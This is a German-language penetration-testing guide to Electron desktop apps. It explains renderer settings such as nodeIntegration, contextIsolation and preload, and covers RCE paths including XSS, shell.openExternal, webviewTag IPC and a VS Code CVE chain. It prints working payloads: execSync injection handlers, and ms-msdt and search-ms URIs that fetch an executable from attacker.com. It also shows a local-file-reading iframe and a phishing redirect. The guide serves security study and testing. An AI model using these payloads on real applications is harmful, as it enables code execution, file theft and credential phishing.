# Electron-Desktop-Apps

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="introduction"></span>Einführung

Electron kombiniert einen privilegierten **Node.js** -Hauptprozess mit **Chromium** -Rendererprozessen. Electron ist kein Webbrowser: Anwendungscode kann gezielt Funktionen wie den Zugriff auf das Dateisystem und die Shell verfügbar machen. Daher erfordert das Laden nicht vertrauenswürdiger Inhalte eine strengere Abgrenzung als bei einer gewöhnlichen Website.<sup>[[21]](#references)</sup>

Der Code einer Electron-Anwendung ist üblicherweise in einem `.asar`-Archiv verpackt. Extrahieren Sie es, bevor Sie den Quellcode überprüfen:

```bash
npx asar extract app.asar destfolder #Extract everything
npx asar extract-file app.asar main.js #Extract just a file
```

Die `package.json` der Anwendung gibt ihren Haupteinstiegspunkt an. Diese Datei erstellt üblicherweise Rendererfenster und legt deren sicherheitsrelevante `webPreferences` fest.

```json
{
  "name": "standard-notes",
  "main": "./app/index.js",
```

Electron hat zwei Haupttypen von Prozessen:

- Hauptprozess (hat vollständigen Zugriff auf NodeJS)
- Rendererprozess (sollte aus Sicherheitsgründen nur eingeschränkten Zugriff auf NodeJS haben)

![Electron-Desktop-Apps – Einführung: Rendererprozess (sollte aus Sicherheitsgründen nur eingeschränkten Zugriff auf NodeJS haben)](<../../images/image (182).png>)

Ein **Rendererprozess** ist ein Browserfenster, das eine Datei lädt:<sup>[[3]](#references)</sup>

```javascript
const { BrowserWindow } = require("electron")
let win = new BrowserWindow()

//Open Renderer Process
win.loadURL(`file://path/to/index.html`)
```

Der **Hauptprozess** konfiguriert jeden Rendererprozess, üblicherweise beim Erstellen eines `BrowserWindow`. Sichere Einstellungen verringern das Risiko, dass eine Kompromittierung des Renderers zur Ausführung nativen Codes führt. Sie machen nicht vertrauenswürdige Inhalte jedoch nicht grundsätzlich sicher.<sup>[[21]](#references)[[22]](#references)</sup>

Überprüfen Sie mindestens die folgenden Renderer-Einstellungen:<sup>[[22]](#references)</sup>

- **`nodeIntegration`** ist standardmäßig auf `false` gesetzt. Wird diese Option aktiviert, erhält JavaScript im Renderer Zugriff auf Node.js-APIs und die Sandbox dieses Renderers wird deaktiviert.
- **`contextIsolation`** ist standardmäßig auf `true` gesetzt. Dadurch wird der JavaScript-Kontext der Seite von dem Kontext getrennt, den Preload-Skripte und interne Electron-Komponenten verwenden.
- Für **`preload`** ist standardmäßig kein Pfad festgelegt. Ein konfiguriertes Preload-Skript wird vor den Seitenskripten ausgeführt und kann über `contextBridge` eng begrenzte APIs bereitstellen.
- **`sandbox`** ist seit Electron 20 standardmäßig auf `true` gesetzt. Die Option schränkt den Zugriff des Renderers auf Betriebssystemressourcen ein. Mit `nodeIntegration: true` wird sie deaktiviert.
- **`nodeIntegrationInWorker`** ist standardmäßig auf `false` gesetzt und steuert die Node.js-Integration in Web Workers.
- **`nodeIntegrationInSubFrames`** ist standardmäßig auf `false` gesetzt.
  - Ist **`nodeIntegration`** **aktiviert**, können **Node.js-APIs** auf Webseiten verwendet werden, die innerhalb einer Electron-Anwendung in **iframes geladen** werden.
  - Ist **`nodeIntegration`** **deaktiviert**, werden Preloads im iframe geladen.

Konfigurationsbeispiel:

```javascript
const mainWindowOptions = {
  title: "Discord",
  backgroundColor: getBackgroundColor(),
  width: DEFAULT_WIDTH,
  height: DEFAULT_HEIGHT,
  minWidth: MIN_WIDTH,
  minHeight: MIN_HEIGHT,
  transparent: false,
  frame: false,
  resizable: true,
  show: isVisible,
  webPreferences: {
    blinkFeatures: "EnumerateDevices,AudioOutputDevices",
    nodeIntegration: false,
    contextIsolation: false,
    sandbox: false,
    nodeIntegrationInSubFrames: false,
    preload: _path2.default.join(__dirname, "mainScreenPreload.js"),
    nativeWindowOpen: true,
    enableRemoteModule: false,
    spellcheck: true,
  },
}
```

Einige **RCE-Payloads** von [hier](https://7as.es/electron/nodeIntegration_rce.txt):<sup>[[7]](#references)</sup>

```html
Example Payloads (Windows):
<img
  src="x"
  onerror="alert(require('child_process').execSync('calc').toString());" />

Example Payloads (Linux & MacOS):
<img
  src="x"
  onerror="alert(require('child_process').execSync('gnome-calculator').toString());" />
<img
  src="x"
  onerror="alert(require('child_process').execSync('/System/Applications/Calculator.app/Contents/MacOS/Calculator').toString());" />
<img
  src="x"
  onerror="alert(require('child_process').execSync('id').toString());" />
<img
  src="x"
  onerror="alert(require('child_process').execSync('ls -l').toString());" />
<img
  src="x"
  onerror="alert(require('child_process').execSync('uname -a').toString());" />
```

### <span class="translation-source-anchor" id="popup-handling-in-embedded-previews"></span>Behandlung von Popups in eingebetteten Vorschauen

Wenn eine Electron-App skriptfähiges HTML einbettet und `window.open` nur in der Vorschau überschreibt, kann ein neu erstellter untergeordneter Frame weiterhin eine nicht modifizierte Popup-API bereitstellen. Im gemeldeten ChatGPT-Classic-Client öffnete dieser Aufruf ohne Benutzeraktion ein Popup. Dies war clientspezifisch; die Vorschau wurde später korrigiert. Siehe die [Popup-Technik für untergeordnete Frames](../../pentesting-web/xss-cross-site-scripting/iframes-in-xss-and-csp.md#child-frame-popup-api-bypasses-a-patched-wrapper) zu den Voraussetzungen für die Sandbox und zum Beispiel.<sup>[[26]](#references)</sup>

### <span class="translation-source-anchor" id="capture-traffic"></span>Datenverkehr mitschneiden

Ändern Sie die start-main-Konfiguration und fügen Sie die Verwendung eines Proxys hinzu, zum Beispiel:

```javascript
"start-main": "electron ./dist/main/main.js --proxy-server=127.0.0.1:8080 --ignore-certificateerrors",
```

## <span class="translation-source-anchor" id="static-asar-to-native-boundary-tracing-with-rea"></span>Statische Nachverfolgung der ASAR-Native-Grenze mit REA

**REA** kann ein ASAR-Archiv oder ein extrahiertes Anwendungsverzeichnis lesen, ohne den JavaScript-Bootstrap auszuführen. Der Anwendungsgraph erfasst Paketeinstiegspunkte, gebündelte Module, `BrowserWindow`- und Preload-Einstellungen, `contextBridge`-Mitglieder, IPC-Registrierungen, Anforderungen nativer Add-ons und Quellzuordnungs-Identitäten. Dies bietet einen Ausgangspunkt, um eine im Renderer offengelegte Funktion bis zu einem privilegierten Handler im Hauptprozess zurückzuverfolgen.<sup>[[23]](#references)[[24]](#references)</sup>

```bash
rea analyze-javascript-application /absolute/path/to/app.asar --json > application-evidence.json
```

Für eine wörtliche Feature-Zeichenfolge übergeben Sie den vollständigen Evidence-Datensatz als `application` und ersetzen Sie den Startwert durch einen im Ziel beobachteten Wert:<sup>[[25]](#references)</sup>

```bash
node --input-type=module -e '
import { readFileSync, writeFileSync } from "node:fs";
const application = JSON.parse(readFileSync("application-evidence.json", "utf8"));
writeFileSync("trace-input.json", JSON.stringify({
  application, seed: { kind: "string", value: "search-result" }, direction: "both"
}));'
rea trace-application-feature ./trace-input.json --json
```

Der gleiche Workflow `trace_application_feature` akzeptiert als Startwert auch ein beobachtetes wörtliches API-Mitglied, einen IPC-Kanal oder ein Modul. Überprüfen Sie den resultierenden Handler-Pfad, mögliche Validierungen und die Übergabe an nativen Code anhand der zurückgegebenen Quellpositionen. Ein Renderer-`invoke` wird nur einem eindeutigen Kandidaten `ipcMain.handle`/`handleOnce` auf demselben exakt übereinstimmenden wörtlichen Kanal zugeordnet; für `send` ist entsprechend ein eindeutiger Kandidat `ipcMain.on`/`once`/`addListener` erforderlich. Dynamische oder doppelte Handler bleiben ungeklärt. Ein angefordertes `.node`-Mitglied ist kein verifizierter nativer Export; passende Hopper-/Ghidra-Evidence muss denselben Artefakt-Digest aufweisen, bevor diese Schlussfolgerung gezogen werden kann. Statische Erreichbarkeit beweist außerdem nicht, dass der Pfad ausgeführt wurde.<sup>[[24]](#references)[[25]](#references)</sup>

Informationen zur Vertrauensgrenze zwischen Renderer und Hauptprozess sowie zur Handler-Validierung finden Sie unter [RCE in Electron über IPC durch contextIsolation](electron-contextisolation-rce-via-ipc.md).

Informationen zu nativen Folgeschritten auf Anbieterseite finden Sie unter [Tools und grundlegende Methoden des Reverse Engineerings](../../reversing/reversing-tools-basic-methods/#evidence-backed-native-investigation-with-rea).

## <span class="translation-source-anchor" id="electron-auto-update-attack-surface"></span>Angriffsfläche von Electron-Auto-Updates

Informationen zur Integrität von Release-Feeds, zu Rollbacks, zur Verwechslung signierter Kanäle und zu TOCTOU-Problemen bei Staging-Dateien finden Sie unter [Vertrauensgrenzen bei Electron-Auto-Updates](electron-auto-update-trust-boundaries.md).

## <span class="translation-source-anchor" id="electron-local-code-injection"></span>Lokale Code-Injektion in Electron

Wenn Sie lokalen Schreibzugriff oder Instrumentierungszugriff auf eine installierte App haben, finden Sie unter [Lokale Code-Injektion und Manipulation von Snapshots in Electron](electron-local-code-injection-and-snapshot-tampering.md) Informationen zu ASAR-/Hauptprozess- und V8-Snapshot-Pfaden sowie zu den betriebssystemspezifischen Links.

## <span class="translation-source-anchor" id="rce-xss--nodeintegration"></span>Remote-Code-Ausführung: XSS + nodeIntegration

Wenn **nodeIntegration** auf **on** gesetzt ist, kann das JavaScript einer Webseite Node.js-Funktionen einfach durch den Aufruf von `require()` verwenden. Unter Windows lässt sich beispielsweise die Rechneranwendung folgendermaßen ausführen:

```html
<script>
  require("child_process").exec("calc")
  // or
  top.require("child_process").exec("open /System/Applications/Calculator.app")
</script>
```

<figure><img src="../../images/image (1110).png" alt=""><figcaption></figcaption></figure>

## RCE: Preload

Das in dieser Einstellung angegebene Skript wird **vor anderen Skripten im Renderer geladen** und hat daher **unbegrenzten Zugriff auf Node-APIs**:

```javascript
new BrowserWindow{
  webPreferences: {
    nodeIntegration: false,
    preload: _path2.default.join(__dirname, 'perload.js'),
  }
});
```

Das Skript kann daher Node-Funktionen für Seiten bereitstellen:

```javascript:preload.js
typeof require === "function"
window.runCalc = function () {
  require("child_process").exec("calc")
}
```

```html:index.html
<body>
  <script>
    typeof require === "undefined"
    runCalc()
  </script>
</body>
```

> [!NOTE] > **Wenn `contextIsolation` aktiviert ist, funktioniert das nicht**

## <span class="translation-source-anchor" id="rce-xss--contextisolation"></span>RCE: XSS + Kontextisolation

_**contextIsolation**_ führt zu **getrennten Kontexten zwischen den Skripten der Webseite und dem internen JavaScript-Code von Electron** , sodass sich die JavaScript-Ausführung des jeweiligen Codes nicht gegenseitig beeinflusst. Dies ist eine notwendige Funktion, um die Möglichkeit einer RCE auszuschließen.

Wenn die Kontexte nicht isoliert sind, kann ein Angreifer:

1. **Beliebiges JavaScript im Renderer ausführen** (XSS oder Weiterleitung zu externen Seiten)
2. **Die integrierte Methode überschreiben** , die im Preload- oder internen Electron-Code verwendet wird, und durch eine eigene Funktion ersetzen
3. Die Verwendung der **überschriebenen Funktion** **auslösen**
4. RCE?

Es gibt zwei Stellen, an denen integrierte Methoden überschrieben werden können: im Preload-Code oder im internen Electron-Code:


{{#ref}}
electron-contextisolation-rce-via-preload-code.md
{{#endref}}


{{#ref}}
electron-contextisolation-rce-via-electron-internal-code.md
{{#endref}}


{{#ref}}
electron-contextisolation-rce-via-ipc.md
{{#endref}}

### <span class="translation-source-anchor" id="bypass-click-event"></span>Klickereignis umgehen

Wenn beim Klicken auf einen Link Einschränkungen gelten, kannst du sie möglicherweise umgehen, indem du **mit der mittleren Maustaste klickst** , statt mit der linken Maustaste.

```javascript
window.addEventListener('click', (e) => {
```

## <span class="translation-source-anchor" id="rce-via-shellopenexternal"></span>RCE über shell.openExternal

Weitere Informationen zu diesen Beispielen findest du unter [https://shabarkin.medium.com/1-click-rce-in-electron-applications-79b52e1fe8b8](https://shabarkin.medium.com/1-click-rce-in-electron-applications-79b52e1fe8b8) und [https://benjamin-altpeter.de/shell-openexternal-dangers/](https://benjamin-altpeter.de/shell-openexternal-dangers/)<sup>[[8]](#references)[[9]](#references)</sup>

Bei der Bereitstellung einer Electron-Desktopanwendung ist es entscheidend, die richtigen Einstellungen für `nodeIntegration` und `contextIsolation` sicherzustellen. Es steht fest, dass **clientseitige Remotecodeausführung (RCE)** , die vom Hauptprozess aus auf Preload-Skripte oder den nativen Code von Electron abzielt, durch diese Einstellungen wirksam verhindert wird.

Wenn ein Nutzer mit Links interagiert oder neue Fenster öffnet, werden bestimmte Ereignis-Listener ausgelöst, die für die Sicherheit und Funktionalität der Anwendung entscheidend sind:

```javascript
webContents.on("new-window", function (event, url, disposition, options) {}
webContents.on("will-navigate", function (event, url) {}
```

Diese Listener werden **von der Desktopanwendung überschrieben** , um ihre eigene **Geschäftslogik** umzusetzen. Die Anwendung prüft, ob ein aufgerufener Link intern oder in einem externen Webbrowser geöffnet werden soll. Diese Entscheidung wird üblicherweise über eine Funktion namens `openInternally` getroffen. Gibt diese Funktion `false` zurück, bedeutet das, dass der Link extern mithilfe der Funktion `shell.openExternal` geöffnet werden soll.

**Hier ist ein vereinfachter Pseudocode:**

![https://miro.medium.com/max/1400/1*iqX26DMEr9RF7nMC1ANMAA.png](<../../images/image (261).png>)

![https://miro.medium.com/max/1400/1*ZfgVwT3X1V_UfjcKaAccag.png](<../../images/image (963).png>)

Die Best Practices zur Sicherheit von Electron JS raten davon ab, nicht vertrauenswürdige Inhalte mit der Funktion `openExternal` zu akzeptieren, da dies über verschiedene Protokolle zu RCE führen könnte. Betriebssysteme unterstützen verschiedene Protokolle, die RCE auslösen können. Ausführliche Beispiele und weitere Erläuterungen zu diesem Thema finden sich in [dieser Ressource](https://positive.security/blog/url-open-rce#windows-10-19042), die Beispiele für Windows-Protokolle enthält, mit denen sich diese Schwachstelle ausnutzen lässt.<sup>[[10]](#references)</sup>

Unter macOS kann die Funktion `openExternal` ausgenutzt werden, um beliebige Befehle auszuführen, wie in `shell.openExternal('file:///System/Applications/Calculator.app')`.

**Beispiele für die Ausnutzung von Windows-Protokollen:**

```html
<script>
  window.open(
    "ms-msdt:id%20PCWDiagnostic%20%2Fmoreoptions%20false%20%2Fskip%20true%20%2Fparam%20IT_BrowseForFile%3D%22%5Cattacker.comsmb_sharemalicious_executable.exe%22%20%2Fparam%20IT_SelectProgram%3D%22NotListed%22%20%2Fparam%20IT_AutoTroubleshoot%3D%22ts_AUTO%22"
  )
</script>

<script>
  window.open(
    "search-ms:query=malicious_executable.exe&crumb=location:%5C%5Cattacker.com%5Csmb_share%5Ctools&displayname=Important%20update"
  )
</script>

<script>
  window.open(
    "ms-officecmd:%7B%22id%22:3,%22LocalProviders.LaunchOfficeAppForResult%22:%7B%22details%22:%7B%22appId%22:5,%22name%22:%22Teams%22,%22discovered%22:%7B%22command%22:%22teams.exe%22,%22uri%22:%22msteams%22%7D%7D,%22filename%22:%22a:/b/%2520--disable-gpu-sandbox%2520--gpu-launcher=%22C:%5CWindows%5CSystem32%5Ccmd%2520/c%2520ping%252016843009%2520&&%2520%22%22%7D%7D"
  )
</script>
```

## <span class="translation-source-anchor" id="rce-webviewtag--vulnerable-preload-ipc--shellopenexternal"></span>RCE: webviewTag + verwundbare Preload-IPC + shell.openExternal

Diese Schwachstelle findet sich in **[diesem Bericht](https://flatt.tech/research/posts/escaping-electron-isolation-with-obsolete-feature/)**.<sup>[[11]](#references)</sup>

Das **webviewTag** ist eine **veraltete Funktion** , die die Verwendung von **NodeJS** im **Renderer-Prozess** ermöglicht und deaktiviert werden sollte, da sich damit ein Skript im Preload-Kontext laden lässt, etwa:

```xml
<webview src="https://example.com/" preload="file://malicious.example/test.js"></webview>
```

Ein Angreifer, dem es gelingt, eine beliebige Seite zu laden, könnte dieses Tag daher verwenden, um ein **beliebiges Preload-Skript zu laden**.

Dieses Preload-Skript wurde anschließend missbraucht, um einen **verwundbaren IPC-Dienst (`skype-new-window`)** aufzurufen, der wiederum **`shell.openExternal`** aufrief, um RCE zu erreichen:

```javascript
(async() => {
    const { ipcRenderer } = require("electron");
    await ipcRenderer.invoke("skype-new-window", "https://example.com/EXECUTABLE_PATH");
    setTimeout(async () => {
        const username = process.execPath.match(/C:\\Users\\([^\\]+)/);
        await ipcRenderer.invoke("skype-new-window", `file:///C:/Users/${username[1]}/Downloads/EXECUTABLE_NAME`);
    }, 5000);
})();
```

## <span class="translation-source-anchor" id="reading-internal-files-xss--contextisolation"></span>Interne Dateien lesen: XSS + contextIsolation

**Wenn `contextIsolation` deaktiviert ist, lassen sich Tags wie `<webview>`** ähnlich wie `<iframe>` zum Auslesen und Exfiltrieren lokaler Dateien verwenden. Ein Beispiel zeigt, wie sich diese Schwachstelle ausnutzen lässt, um den Inhalt interner Dateien auszulesen:<sup>[[2]](#references)</sup>

![RCE: webviewTag + verwundbare Preload-IPC + shell.openExternal – Interne Dateien lesen: XSS + contextIsolation: Durch das Deaktivieren von contextIsolation lassen sich Tags verwenden, ähnlich wie , um ...](<../../images/1 u1jdRYuWAEVwJmf_F2ttJg (1).png>)

Außerdem wird eine weitere Methode zum **Lesen einer internen Datei** vorgestellt, die eine kritische Schwachstelle zum Auslesen lokaler Dateien in einer Electron-Desktop-App aufzeigt. Dabei wird ein Skript eingeschleust, um die Anwendung auszunutzen und Daten zu exfiltrieren:

```html
<br /><br /><br /><br />
<h1>
  pwn<br />
  <iframe onload="j()" src="/etc/hosts">xssxsxxsxs</iframe>
  <script type="text/javascript">
    function j() {
      alert(
        "pwned contents of /etc/hosts :\n\n " +
          frames[0].document.body.innerText
      )
    }
  </script>
</h1>
```

## <span class="translation-source-anchor" id="rce-xss--old-chromium"></span>**RCE: XSS + altes Chromium**

Wenn die in der Anwendung gebündelte **Chromium** -Version veraltet ist und bekannte Schwachstellen aufweist, kann sie möglicherweise ausgenutzt werden, um XSS in RCE umzuwandeln.<sup>[[20]](#references)</sup>\
Ein Beispiel findet sich in diesem **Bericht**: [https://blog.electrovolt.io/posts/discord-rce/](https://blog.electrovolt.io/posts/discord-rce/)<sup>[[12]](#references)</sup>

## <span class="translation-source-anchor" id="xss-phishing-via-internal-url-regex-bypass"></span>**XSS-Phishing durch Umgehung des internen URL-Regex**

Wenn du XSS findest, aber **weder RCE auslösen noch interne Dateien stehlen kannst**, kannst du trotzdem versuchen, **Anmeldedaten durch Phishing zu stehlen**.<sup>[[1]](#references)</sup>

Untersuche zunächst den Frontend-Code, um festzustellen, was beim Öffnen einer neuen URL geschieht:

```javascript
webContents.on("new-window", function (event, url, disposition, options) {} // opens the custom openInternally function (it is declared below)
webContents.on("will-navigate", function (event, url) {}                    // opens the custom openInternally function (it is declared below)
```

Der Aufruf von **`openInternally`** entscheidet darüber, ob ein Plattformlink im **Desktop-Fenster** geöffnet wird oder eine Drittanbieterressource im Systembrowser.

Lässt sich die URL-Allowlist-Regex der Funktion umgehen – etwa weil Punkte in einem Hostnamen nicht maskiert wurden –, könnte ein Angreifer XSS missbrauchen, um auf einer vom Angreifer kontrollierten Infrastruktur eine überzeugend wirkende Aufforderung zur Eingabe von Anmeldedaten anzuzeigen:

```html
<script>
  window.open("<http://subdomainagoogleq.com/index.html>")
</script>
```

## <span class="translation-source-anchor" id="file-protocol"></span>`file://`-Protokoll

Wie in [der Electron-Sicherheitsanleitung](https://www.electronjs.org/docs/latest/tutorial/security#18-avoid-usage-of-the-file-protocol-and-prefer-usage-of-custom-protocols) erwähnt, haben Seiten, die unter **`file://`** ausgeführt werden, weitreichenden Dateizugriff. Folglich **kann XSS dazu verwendet werden, beliebige Dateien** vom Computer des Benutzers zu laden. Ein korrekt entworfenes **benutzerdefiniertes Protokoll** kann den Zugriff auf eine bestimmte Gruppe von Dateien beschränken.<sup>[[21]](#references)</sup>

Informationen zu einer Umgehung des dateibezogenen Geltungsbereichs im Worker-Kontext bei Vorschauen von Desktop-Assistenten finden Sie unter [Vertrauensgrenzen eingebetteter Browser von KI-Assistenten](../../AI/AI-Embedded-Browser-Trust-Boundaries.md#worker-context-bypass-of-a-local-previews-file-scope).

## <span class="translation-source-anchor" id="remote-module"></span>Remote-Modul

Das Electron-Remote-Modul ermöglicht es **Renderer-Prozessen, auf APIs des Hauptprozesses zuzugreifen**, und erleichtert so die Kommunikation innerhalb einer Electron-Anwendung. Die Aktivierung dieses Moduls birgt jedoch erhebliche Sicherheitsrisiken. Es vergrößert die Angriffsfläche der Anwendung und macht sie anfälliger für Sicherheitslücken wie Cross-Site-Scripting-Angriffe (XSS).

> [!TIP]
> Obwohl das **remote** -Modul einige APIs des Hauptprozesses für Renderer-Prozesse bereitstellt, ist es nicht ohne Weiteres möglich, allein durch den Missbrauch der Komponenten RCE zu erlangen. Die Komponenten könnten jedoch vertrauliche Informationen offenlegen.

> [!WARNING]
> Viele Apps, die das Remote-Modul noch verwenden, tun dies so, dass **NodeIntegration im Renderer-Prozess aktiviert sein muss** – ein **erhebliches Sicherheitsrisiko**.

Das in Electron integrierte Modul `remote` wurde zunächst als veraltet eingestuft und anschließend entfernt. Anwendungen, die dessen Modell weiterhin benötigen, können das separate Paket `@electron/remote` verwenden. Aufgrund der Auswirkungen auf Sicherheit und Leistung sollten Sie es vermeiden, nicht vertrauenswürdigen Renderern Remote-ähnliche Funktionen bereitzustellen.

Bei `@electron/remote` muss es zunächst **im Hauptprozess initialisiert** werden:

```javascript
const remoteMain = require('@electron/remote/main')
remoteMain.initialize()
[...]
function createMainWindow() {
  mainWindow = new BrowserWindow({
  [...]
  })
  remoteMain.enable(mainWindow.webContents)
```

Anschließend kann der Renderer-Prozess Objekte aus dem Modul importieren:

```javascript
import { dialog, getCurrentWindow } from '@electron/remote'
```

Der **[Blogbeitrag](https://blog.doyensec.com/2021/02/16/electron-apis-misuse.html)** nennt einige interessante **Funktionen** , die das Objekt **`app`** aus dem Remote-Modul bereitstellt:<sup>[[6]](#references)</sup>

- **`app.relaunch([options])`**  
   - **Startet** die Anwendung neu, indem die aktuelle Instanz **beendet** und eine neue **gestartet** wird. Nützlich für **App-Updates** oder erhebliche **Statusänderungen**.
- **`app.setAppLogsPath([path])`**  
   - **Definiert** oder **erstellt** ein Verzeichnis zum Speichern von **App-Protokollen**. Die Protokolle können mit **`app.getPath()`** oder **`app.setPath(pathName, newPath)`** **abgerufen** oder **geändert** werden.
- **`app.setAsDefaultProtocolClient(protocol[, path, args])`**  
   - **Registriert** die aktuelle ausführbare Datei als **Standardhandler** für ein angegebenes **Protokoll**. Bei Bedarf können Sie einen **benutzerdefinierten Pfad** und **Argumente** angeben.
- **`app.setUserTasks(tasks)`**  
   - **Fügt** der **Sprungliste** (unter Windows) Aufgaben in der Kategorie **Aufgaben** hinzu. Jede Aufgabe kann steuern, wie die App **gestartet** wird oder welche **Argumente** übergeben werden.
- **`app.importCertificate(options, callback)`**  
   - **Importiert** ein **PKCS#12-Zertifikat** in den systemweiten **Zertifikatspeicher** (nur unter Linux). Mit einem **Callback** kann das Ergebnis verarbeitet werden.
- **`app.moveToApplicationsFolder([options])`**  
   - **Verschiebt** die Anwendung in den Ordner **Programme** (unter macOS). Dies sorgt für eine **standardmäßige Installation** auf Mac-Computern.
- **`app.setJumpList(categories)`**  
   - **Legt** eine **benutzerdefinierte Sprungliste** unter **Windows** fest oder **entfernt** sie. Sie können **Kategorien** festlegen, um zu organisieren, wie Aufgaben dem Benutzer angezeigt werden.
- **`app.setLoginItemSettings(settings)`**  
   - **Konfiguriert** , welche **ausführbaren Dateien** beim **Anmelden** zusammen mit ihren **Optionen** gestartet werden (nur macOS und Windows).
  
Example:

```javascript
Native.app.relaunch({args: [], execPath: "/System/Applications/Calculator.app/Contents/MacOS/Calculator"});
Native.app.exit()
```

## <span class="translation-source-anchor" id="systempreferences-module"></span>systemPreferences-Modul

Die **primäre API** für den Zugriff auf Systemeinstellungen und das **Auslösen von Systemereignissen** in Electron. Methoden wie **subscribeNotification**, **subscribeWorkspaceNotification**, **getUserDefault** und **setUserDefault** sind alle **Teil** dieses Moduls.

**Beispielverwendung:**

```javascript
const { systemPreferences } = require('electron');

// Subscribe to a specific notification
systemPreferences.subscribeNotification('MyCustomNotification', (event, userInfo) => {
  console.log('Received custom notification:', userInfo);
});

// Get a user default key from macOS
const recentPlaces = systemPreferences.getUserDefault('NSNavRecentPlaces', 'array');
console.log('Recent Places:', recentPlaces);
```

### <span class="translation-source-anchor" id="subscribenotification--subscribeworkspacenotification"></span>**Benachrichtigung abonnieren / Arbeitsbereichsbenachrichtigung abonnieren**

* **Empfängt** **native macOS-Mitteilungen** über NSDistributedNotificationCenter.  
* Vor **macOS Catalina** konnte man **alle** verteilten Mitteilungen abfangen, indem man CFNotificationCenterAddObserver **nil** übergab.  
* Nach **Catalina / Big Sur** können Sandbox-Apps weiterhin **viele Ereignisse** **abonnieren** (zum Beispiel **Sperren und Entsperren des Bildschirms**, **das Einbinden von Volumes**, **Netzwerkaktivitäten** usw.), indem sie Mitteilungen **nach Namen** registrieren.

### <span class="translation-source-anchor" id="getuserdefault--setuserdefault"></span>**Benutzerstandard abrufen / Benutzerstandard festlegen**

* **Stellt eine Schnittstelle** zu **NSUserDefaults** bereit, das **Anwendungs** - oder **globale** Einstellungen unter macOS speichert.
    
* **getUserDefault** kann vertrauliche Informationen **abrufen** , etwa **zuletzt verwendete Dateipfade** oder den **geografischen Standort des Benutzers**.
    
* **setUserDefault** kann diese Einstellungen **ändern** und dadurch möglicherweise die **Konfiguration** einer App beeinflussen.
    
* In **älteren Electron-Versionen** (vor v8.3.0) war nur die **Standard-Suite** von NSUserDefaults **zugänglich**.

## Shell.showItemInFolder

Diese Funktion zeigt die angegebene Datei in einem Dateimanager an. Auf betroffenen Plattformen und Versionen konnte diese Interaktion **die Datei automatisch ausführen**.

Weitere Informationen finden Sie unter [https://blog.doyensec.com/2021/02/16/electron-apis-misuse.html](https://blog.doyensec.com/2021/02/16/electron-apis-misuse.html)<sup>[[6]](#references)</sup>

## <span class="translation-source-anchor" id="content-security-policy"></span>Inhaltssicherheitsrichtlinie

Electron-Apps sollten über eine **Content Security Policy (CSP)** verfügen, um **XSS-Angriffe zu verhindern**. Die **CSP** ist ein **Sicherheitsstandard** , der dabei hilft, die **Ausführung** von **nicht vertrauenswürdigem Code** im Browser zu **verhindern** .

Sie wird normalerweise in der Datei **konfiguriert** , **`main.js`** oder in der Vorlage **`index.html`** , wobei sich die CSP in einem **Meta-Tag** befindet.

Weitere Informationen finden Sie unter:


{{#ref}}
../../pentesting-web/content-security-policy-csp-bypass/README.md
{{#endref}}


## <span class="translation-source-anchor" id="rce-webview-csp--postmessage-trust--local-file-loading-vs-code-163"></span>RCE: Webview-CSP + postMessage-Vertrauen + Laden lokaler Dateien (VS Code 1.63)

Diese Angriffskette aus der Praxis betraf Visual Studio Code 1.63 (CVE-2021-43908) und zeigt, wie ein einzelner Markdown-basierter XSS-Angriff in einer Webview zu vollständiger RCE eskaliert werden kann, wenn CSP, postMessage und Scheme-Handler falsch konfiguriert sind. Öffentlicher PoC: https://github.com/Sudistark/vscode-rce-electrovolt<sup>[[13]](#references)</sup>

Überblick über die Angriffskette
- Erster XSS-Angriff über die CSP der Webview: Die generierte CSP enthielt `style-src 'self' 'unsafe-inline'` und ermöglichte damit Inline-/stilbasierte Injection in einem `vscode-webview://`-Kontext. Das Payload sendete ein Beacon an `/stealID`, um die extensionId der Ziel-Webview auszulesen.
- URL der Ziel-Webview erstellen: Mit der durchgesickerten ID wird `vscode-webview://<extensionId>/.../<publicUrl>` erstellt.
- Zweiter XSS-Angriff durch Vertrauen in postMessage: Die äußere Webview vertraute `window.postMessage` ohne strenge Prüfung von Ursprung und Typ und lud angreifergesteuertes HTML mit `allowScripts: true`.
- Laden lokaler Dateien durch Umschreiben von Scheme und Pfad: Das Payload schrieb `file:///...` in `vscode-file://vscode-app/...` um und ersetzte `exploit.md` durch `RCE.html`. Dabei wurde die schwache Pfadvalidierung ausgenutzt, um eine privilegierte lokale Ressource zu laden.
- RCE in einer Node-fähigen Umgebung: Das geladene HTML wurde mit verfügbaren Node-APIs ausgeführt und ermöglichte so die Ausführung von Betriebssystembefehlen.

Beispiel für ein RCE-Grundelement im finalen Kontext
```js
// RCE.html (executed in a Node-enabled webview context)
require('child_process').exec('calc.exe');            // Windows
require('child_process').exec('/System/Applications/Calculator.app'); // macOS
```

Weiterführende Informationen zu Vertrauensproblemen bei postMessage:

{{#ref}}
../../pentesting-web/postmessage-vulnerabilities/README.md
{{#endref}}

## <span class="translation-source-anchor" id="vs-code--githubdev-synthetic-webview-shortcuts--declarative-extension-command-bridges"></span>VS Code / github.dev: synthetische Webview-Tastenkürzel + deklarative Erweiterungsbefehlsbrücken

Informationen zur Installation von VS-Code-Erweiterungen und zur Ausführung von `activate()` statt zum Umgehen der Vertrauensgrenze einer Webview finden Sie unter [Ausführung durch Ablegen und Teilen von VS-Code-Erweiterungen](../vscode-extension-abuse.md).

Eine andere Klasse von Umgehungen der VS-Code-Webview trat im Juni 2026 auf: **nicht vertrauenswürdiges JavaScript in einer Notebook-/Vorschau-Webview konnte privilegierte globale Tastenkürzel synthetisieren** , weil der Webview-Preload `keydown`-Daten an die Host-Workbench weiterleitete und der Host sie als echte Benutzereingabe verarbeitete.<sup>[[14]](#references)</sup>

Dies ist Teil einer umfassenderen Geschichte von Angriffen auf Vertrauensgrenzen in IDEs, bei denen projektgesteuerte Inhalte privilegierte Editorfunktionen erreichen.<sup>[[19]](#references)</sup>

### <span class="translation-source-anchor" id="boundary-failure"></span>Fehler an der Vertrauensgrenze

Wenn eine Cross-Origin-/sandboxed-Webview vom Angreifer kontrollierte Tastaturfelder (`key`, `code`, `keyCode`, Modifikatoren, `repeat`) in eine privilegierte `postMessage`-/Message-Port-Brücke übernimmt, **ohne `event.isTrusted` zu prüfen**, kann JavaScript in der Webview Workbench-Tastenkürzel ausführen:<sup>[[14]](#references)[[15]](#references)</sup>

```javascript
window.dispatchEvent(
  new KeyboardEvent("keydown", {
    key: "a",
    code: "KeyA",
    keyCode: 65,
    ctrlKey: true,
    shiftKey: true,
  })
)
```

